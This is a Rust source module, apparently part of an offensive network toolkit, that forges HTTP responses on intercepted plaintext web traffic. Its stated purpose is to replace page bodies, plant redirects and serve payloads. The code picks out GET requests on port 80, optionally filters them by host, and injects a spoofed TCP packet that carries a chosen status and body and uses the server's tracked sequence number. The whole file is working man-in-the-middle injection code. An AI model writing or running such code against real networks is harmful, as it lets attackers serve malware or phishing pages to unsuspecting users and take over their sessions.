//! Forge HTTP responses: replace page bodies, plant redirects, serve payloads.

use std::net::Ipv4Addr;

use crate::attack::{IsnTracker, MacCache};
use crate::net::raw::Injector;
use crate::types::DecodedPacket;

const PSH_ACK: u8 = 0x18;

pub struct HttpForger {
    pub status: String,
    pub body: Vec<u8>,
    pub content_type: String,
    pub only: Vec<String>,
    macs: MacCache,
}

impl HttpForger {
    pub fn new(status: &str, body: Vec<u8>, content_type: &str, only: Vec<String>) -> Self {
        Self {
            status: status.to_string(),
            body,
            content_type: content_type.to_string(),
            only,
            macs: MacCache::new(),
        }
    }

    pub fn on_packet(&mut self, p: &DecodedPacket, injector: &Injector, isn: &IsnTracker) -> bool {
        let flow = match &p.flow_key {
            Some(f) => f.clone(),
            None => return false,
        };
        if flow.dst_port != 80 {
            return false;
        }
        if p.get_field("http.method") != Some("GET") {
            return false;
        }

        let host = p.get_field("http.host").unwrap_or("");
        if !self.only.is_empty() && !self.only.iter().any(|h| host.contains(h.as_str())) {
            return false;
        }

        let server_next = match isn.server_next(&flow) {
            Some(s) => s,
            None => return false,
        };

        let client_seq = match p.get_field("tcp.seq").and_then(|s| s.parse::<u32>().ok()) {
            Some(s) => s,
            None => return false,
        };

        let (client_ip, server_ip) = match (as_v4(flow.src_ip), as_v4(flow.dst_ip)) {
            (Some(a), Some(b)) => (a, b),
            _ => return false,
        };

        let dst_mac = match self.macs.get(client_ip) {
            Some(m) => m,
            None => return false,
        };

        let mut response = format!(
            "HTTP/1.1 {}\r\nContent-Type: {}\r\nContent-Length: {}\r\nConnection: keep-alive\r\nCache-Control: no-store\r\n\r\n",
            self.status,
            self.content_type,
            self.body.len()
        )
        .into_bytes();
        response.extend_from_slice(&self.body);

        // Seq from the server's perspective, ack of the client's GET.
        injector
            .send_tcp(
                dst_mac,
                server_ip,
                client_ip,
                flow.dst_port,
                flow.src_port,
                server_next,
                client_seq.wrapping_add(p.raw_length as u32),
                PSH_ACK,
                &response,
            )
            .is_ok()
    }
}

fn as_v4(ip: std::net::IpAddr) -> Option<Ipv4Addr> {
    match ip {
        std::net::IpAddr::V4(v) => Some(v),
        _ => None,
    }
}